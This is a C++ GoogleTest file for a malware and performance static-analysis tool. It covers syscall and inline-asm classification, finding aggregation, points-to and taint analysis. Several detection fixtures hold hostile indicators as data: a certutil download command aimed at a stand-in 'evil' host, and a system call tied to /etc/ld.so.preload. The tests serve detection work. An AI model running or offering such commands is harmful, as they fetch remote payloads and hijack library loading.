#include "test_helpers.h"
#include "third_party/concurrentqueue/concurrentqueue.h"
#include "traceql_analysis/perf_analyzer.h"
#include "traceql_analysis/points_to.h"
#include "traceql_analysis/taint_tracker.h"
#include "traceql_base/fast_containers.h"
#include "traceql_base/fixpoint_solver.h"
#include "traceql_base/sha256.h"
#include "traceql_ir/ir_asm_classifier.h"
#include "traceql_patterns/project_aggregator.h"

#include <gtest/gtest.h>
#include <string>
#include <vector>

namespace traceql::test {

    TEST(IrPassTest, ClassifiesInlineAsmSyscallsAndIgnoresBenignAsm) {
        const IrAsmFinding sys = classifyInlineAsm("syscall");
        EXPECT_TRUE(sys.matched);
        EXPECT_EQ(sys.tag, "ir-inline-asm-syscall");
        EXPECT_GE(sys.risk_score, 80u);

        const IrAsmFinding int80 = classifyInlineAsm("int $0x80");
        EXPECT_TRUE(int80.matched);
        EXPECT_EQ(int80.tag, "ir-inline-asm-syscall");

        const IrAsmFinding svc = classifyInlineAsm("svc #0");
        EXPECT_TRUE(svc.matched);
        EXPECT_EQ(svc.tag, "ir-inline-asm-syscall");

        const IrAsmFinding rdtsc = classifyInlineAsm("rdtsc");
        EXPECT_TRUE(rdtsc.matched);
        EXPECT_EQ(rdtsc.tag, "ir-inline-asm-anti-analysis");

        EXPECT_FALSE(classifyInlineAsm("nop").matched);
        EXPECT_FALSE(classifyInlineAsm("pause").matched);
        EXPECT_FALSE(classifyInlineAsm("lock xadd %eax, (%rdi)").matched);
    }

    TEST(IrPassTest, MergesIrPassJsonWithAstJsonInProjectAggregator) {
        const std::string ast_json = R"({
      "calls": [
        {
          "caller": "runStage",
          "symbol": "mmap",
          "library": "libc.so.6",
          "kind": "call",
          "behavior_category": "MemoryAllocation",
          "behavior_tags": ["virtual_memory_allocation"],
          "risk_score": 25
        },
        {
          "caller": "runStage",
          "symbol": "irExecHelper",
          "kind": "call",
          "behavior_category": "Benign",
          "risk_score": 0
        }
      ]
    })";

        const std::string ir_json = R"({
      "calls": [
        {
          "caller": "irSyscallHelper",
          "symbol": "__asm_syscall",
          "kind": "inline_asm",
          "is_inline_asm": true,
          "behavior_category": "DirectSyscall",
          "behavior_tags": ["ir-inline-asm-syscall"],
          "risk_score": 85
        },
        {
          "caller": "irExecHelper",
          "symbol": "__ir_inttoptr_call",
          "kind": "indirect_call",
          "is_indirect_call": true,
          "tainted_exec_flow": true,
          "behavior_category": "IndirectCall",
          "behavior_tags": ["ir-inttoptr-exec"],
          "risk_score": 80
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ast_json));
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ir_json));

        const auto findings = aggregator.analyzeProjectFindings("linux", 40, 6.8);
        ASSERT_FALSE(findings.empty());

        bool found_syscall_finding = false;
        bool found_inttoptr_finding = false;
        for (const auto &f : findings) {
            const bool is_high_or_crit = (f.severity == "high" || f.severity == "critical");
            if (f.caller == "irSyscallHelper" && is_high_or_crit && f.risk_score >= 80u) {
                found_syscall_finding = true;
            }
            if (f.caller == "irExecHelper" && is_high_or_crit && f.risk_score >= 80u) {
                found_inttoptr_finding = true;
            }
        }
        EXPECT_TRUE(found_syscall_finding);
        EXPECT_TRUE(found_inttoptr_finding);
    }

    TEST(IrPassTest, PostO2FoldedStringTriggersDatasetMatchInAggregator) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        DatasetLoader loader;
        ASSERT_GT(loader.loadDirectory(datasets_dir.string()), 0u);

        const std::string ir_json = R"({
      "calls": [
        {
          "caller": "stageDownload",
          "symbol": "__ir_folded_string",
          "kind": "ir_folded_string",
          "behavior_category": "Benign",
          "behavior_tags": ["ir-folded-string"],
          "risk_score": 0,
          "arg_literals": ["certutil.exe -urlcache -f http://evil/x"]
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ir_json));

        const auto findings = aggregator.analyzeProjectFindings("windows", 40, 6.8, &loader);
        ASSERT_FALSE(findings.empty());

        bool found_lolbas_match = false;
        for (const auto &f : findings) {
            if (f.caller == "stageDownload" &&
                (f.rule_id.rfind("DS-", 0) == 0 || f.title.find("certutil") != std::string::npos ||
                 f.title.find("Certutil") != std::string::npos ||
                 f.description.find("certutil") != std::string::npos)) {
                found_lolbas_match = true;
                break;
            }
        }
        EXPECT_TRUE(found_lolbas_match);
    }

    TEST(IrPassTest, ResolvedIndirectCallFromPhiOrSelectTriggersFinding) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        DatasetLoader loader;
        ASSERT_GT(loader.loadDirectory(datasets_dir.string()), 0u);

        const std::string ir_json = R"({
      "calls": [
        {
          "caller": "dispatchPayload",
          "symbol": "system",
          "kind": "ir_resolved_indirect_call",
          "is_indirect_call": true,
          "behavior_category": "ProcessThreadOp",
          "behavior_tags": ["ir-resolved-indirect-call"],
          "risk_score": 75,
          "arg_literals": ["/etc/ld.so.preload"]
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ir_json));

        const auto findings = aggregator.analyzeProjectFindings("linux", 40, 6.8, &loader);
        ASSERT_FALSE(findings.empty());

        bool found_high_risk = false;
        for (const auto &f : findings) {
            const bool is_high_or_crit = (f.severity == "high" || f.severity == "critical");
            if (f.caller == "dispatchPayload" && is_high_or_crit && f.risk_score >= 70u) {
                found_high_risk = true;
                break;
            }
        }
        EXPECT_TRUE(found_high_risk);
    }

    TEST(IrPassTest, RecoveredIrStringFilterRejectsNoiseAndAcceptsIndicators) {
        EXPECT_TRUE(isUsefulRecoveredIrString("certutil.exe -urlcache"));
        EXPECT_TRUE(isUsefulRecoveredIrString("/etc/ld.so.preload"));
        EXPECT_TRUE(isUsefulRecoveredIrString("http://127.0.0.1/stage"));

        EXPECT_FALSE(isUsefulRecoveredIrString("short"));
        EXPECT_FALSE(isUsefulRecoveredIrString("aaaaaa"));
        EXPECT_FALSE(isUsefulRecoveredIrString("------"));
        EXPECT_FALSE(isUsefulRecoveredIrString("_ZTS10MyClassName"));
        EXPECT_FALSE(isUsefulRecoveredIrString("_ZTI10MyClassName"));
        EXPECT_FALSE(isUsefulRecoveredIrString("%s: %d (%p)"));
        EXPECT_FALSE(isUsefulRecoveredIrString("%08x-%04x"));

        const std::string with_nuls("certutil.exe\0\0", 14);
        EXPECT_EQ(sanitizeRecoveredIrBytes(with_nuls), "certutil.exe");

        const std::string non_ascii("abc\x01\x02"
                                    "def\0",
                                    9);
        EXPECT_TRUE(sanitizeRecoveredIrBytes(non_ascii).empty());
    }


} // namespace traceql::test

TEST(FastCoreTest, StringPoolFlatHashMapAndConcurrentQueue) {
    using namespace traceql;

    // StringPool check
    StringPool pool;
    uint32_t id1 = pool.intern("test1");
    uint32_t id2 = pool.intern("test2");
    EXPECT_NE(id1, id2);
    EXPECT_EQ(pool.view(id1), "test1");
    EXPECT_EQ(pool.find("test2"), id2);

    // FlatHashMap check
    FlatHashMap<uint32_t, uint32_t> map;
    map.insert_or_assign(id1, 100);
    map.insert_or_assign(id2, 200);
    uint32_t val1 = *map.find(id1);
    EXPECT_EQ(val1, 100u);
    uint32_t val2 = *map.find(id2);
    EXPECT_EQ(val2, 200u);

    // ConcurrentQueue stress test (4 producers, 4 consumers)
    moodycamel::ConcurrentQueue<int> queue(1024);
    std::atomic<int> sum{0};
    auto producer = [&]() {
        for (int i = 0; i < 100; ++i) {
            while (!queue.try_enqueue(i))
                std::this_thread::yield();
        }
    };
    auto consumer = [&]() {
        int item;
        for (int i = 0; i < 100; ++i) {
            while (!queue.try_dequeue(item))
                std::this_thread::yield();
            sum.fetch_add(item);
        }
    };

    std::vector<std::thread> workers;
    for (int i = 0; i < 4; ++i)
        workers.emplace_back(producer);
    for (int i = 0; i < 4; ++i)
        workers.emplace_back(consumer);
    for (auto &t : workers)
        t.join();

    EXPECT_EQ(sum.load(), 4 * 4950); // sum(0..99) = 4950
}

TEST(PointsToTest, SolvesDoublePointerStoreAndLoadAliases) {
    using namespace traceql;
    PointsToGraph g;
    // slot = nullptr
    // pp = &slot
    // *pp = target
    // ptr = slot
    uintptr_t slot = 10, pp = 20, target = 30, ptr = 40;
    g.addAddrOf(slot, target);
    g.addAddrOf(pp, slot);
    g.addLoad(ptr, pp);
    g.solve();

    auto points = g.pointsTo(ptr);
    ASSERT_FALSE(points.empty());
    EXPECT_EQ(points[0], target);
}

TEST(TaintTrackerTest, OneCfaContextIsolatesCleanAndTaintedCallsites) {
    using namespace traceql;
    TaintTracker tt;
    uintptr_t var_key = 10;
    uint64_t callsite1 = 100, callsite2 = 200;

    tt.markTaintedInContext(var_key, callsite1, TaintKind::ExecProtect);
    EXPECT_TRUE(tt.hasTaintInContext(var_key, callsite1));
    EXPECT_FALSE(tt.hasTaintInContext(var_key, callsite2));
}

TEST(FixpointSolverTest, TarjanSccConvergesMutualRecursionSummaries) {
    using namespace traceql;
    FunctionSummaryTable table;
    std::vector<CallEdge> edges = {{"f", "g"}, {"g", "f"}};
    TarjanFixpointSolver solver;

    // Should compute SCC {f, g}
    auto sccs = solver.computeSccs(edges);
    EXPECT_EQ(sccs.size(), 1u);
    EXPECT_EQ(sccs[0].size(), 2u);
}

TEST(Sha256Test, ComputesStandardNistVector) {
    EXPECT_EQ(traceql::sha256Hex("abc"),
              "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
}

TEST(PerfAnalyzerTest, ScoresCleanAndDegradedPrograms) {
    using namespace traceql;
    StructLayoutMetric clean_s{"SmallVec", 16, 8, 0, 1, 2, "vec.h", 10};
    FunctionPerfMetric clean_fn{"draw", "app.cpp", 20, 1, 1, 0, 0, 0, 0, 0, true, true};
    auto clean_report = PerfAnalyzer::buildReport("clean_app", 1, 5, {clean_s}, {clean_fn}, {}, {});
    EXPECT_EQ(clean_report.overall_score, 100u);
    EXPECT_EQ(clean_report.grade, "A+");
    EXPECT_DOUBLE_EQ(clean_report.trace_coverage_pct, 100.0);

    PerfFinding cache_f;
    cache_f.category = PerfCategory::CacheLineSplit;
    cache_f.severity = PerfSeverity::High;
    cache_f.rule_id = "cache/struct-padding";
    cache_f.title = "Excessive struct padding";
    cache_f.function_or_type = "BloatedNode";
    cache_f.impact_score = 75;

    PerfFinding alloc_f;
    alloc_f.category = PerfCategory::HotPathAlloc;
    alloc_f.severity = PerfSeverity::Critical;
    alloc_f.rule_id = "perf/hot-path-alloc";
    alloc_f.title = "Heap allocation inside hot loop";
    alloc_f.function_or_type = "Renderer::draw";
    alloc_f.impact_score = 95;

    FunctionPerfMetric untraced_fn{"Renderer::draw", "renderer.cpp", 42, 2, 4, 4, 1, 2, 1, 0, false, true};
    PerfFinding lock_f;
    lock_f.category = PerfCategory::L1L3Locality;
    lock_f.severity = PerfSeverity::High;
    lock_f.rule_id = "concurrency/lock-in-hot-loop";
    lock_f.title = "Blocking lock in hot path";
    lock_f.function_or_type = "Renderer::draw";
    lock_f.impact_score = 70;

    auto bad_report =
        PerfAnalyzer::buildReport("bad_app", 1, 10, {clean_s}, {untraced_fn}, {cache_f, alloc_f, lock_f}, {});
    EXPECT_LT(bad_report.overall_score, 95u);
    EXPECT_LT(bad_report.sub_scores.cache_locality, 100u);
    EXPECT_LT(bad_report.sub_scores.hot_path_alloc_safety, 100u);
    EXPECT_LT(bad_report.sub_scores.concurrency_locks, 100u);
    EXPECT_DOUBLE_EQ(bad_report.trace_coverage_pct, 0.0);

    const std::string term = PerfAnalyzer::toTerminalReport(bad_report);
    EXPECT_NE(term.find("done"), std::string::npos);
    EXPECT_NE(term.find("% ["), std::string::npos);
    EXPECT_NE(term.find("perf/hot-path-alloc"), std::string::npos);

    const std::string json_str = PerfAnalyzer::toJsonReport(bad_report);
    EXPECT_NE(json_str.find("\"overall_score\""), std::string::npos);
    EXPECT_NE(json_str.find("\"perf_findings\""), std::string::npos);
}

TEST(ProjectAggregatorTest, DeduplicatesStructsAndIngestsPerfFindings) {
    using namespace traceql;
    const std::string tu1 = R"({
        "calls": [],
        "struct_layouts": [
            {"name": "Node", "size_bytes": 128, "align_bytes": 8, "padding_bytes": 32, "cache_lines": 2, "field_count": 6, "file": "node.h", "line": 12}
        ],
        "function_metrics": [
            {"name": "tick", "file": "app.cpp", "line": 30, "loop_depth": 1, "loop_branches": 3, "unhinted_loop_branches": 3, "indirect_calls_in_loops": 0, "pointer_chasing_loads": 2, "hot_alloc_sites": 0, "max_stack_alloca_bytes": 0, "has_trace_zone": false, "is_hot_named": true}
        ],
        "perf_findings": [
            {"category": "cache_line_split", "severity": "medium", "rule_id": "cache/struct-padding", "title": "Padding", "function_or_type": "Node", "file": "node.h", "line": 12, "column": 1, "impact_score": 45, "detail": "32B padding", "recommendation": "Reorder"}
        ]
    })";
    ProjectAggregator agg;
    EXPECT_TRUE(agg.loadPatternJsonContent(tu1));
    EXPECT_TRUE(agg.loadPatternJsonContent(tu1));
    EXPECT_EQ(agg.loadedTuCount(), 2u);
    EXPECT_EQ(agg.structLayouts().size(), 1u);
    EXPECT_EQ(agg.perfFindings().size(), 1u);
    const auto report = agg.buildProgramReport("test_proj");
    EXPECT_EQ(report.total_structs, 1u);
    EXPECT_EQ(report.total_functions, 1u);
    EXPECT_EQ(report.perf_findings.size(), 1u);
}

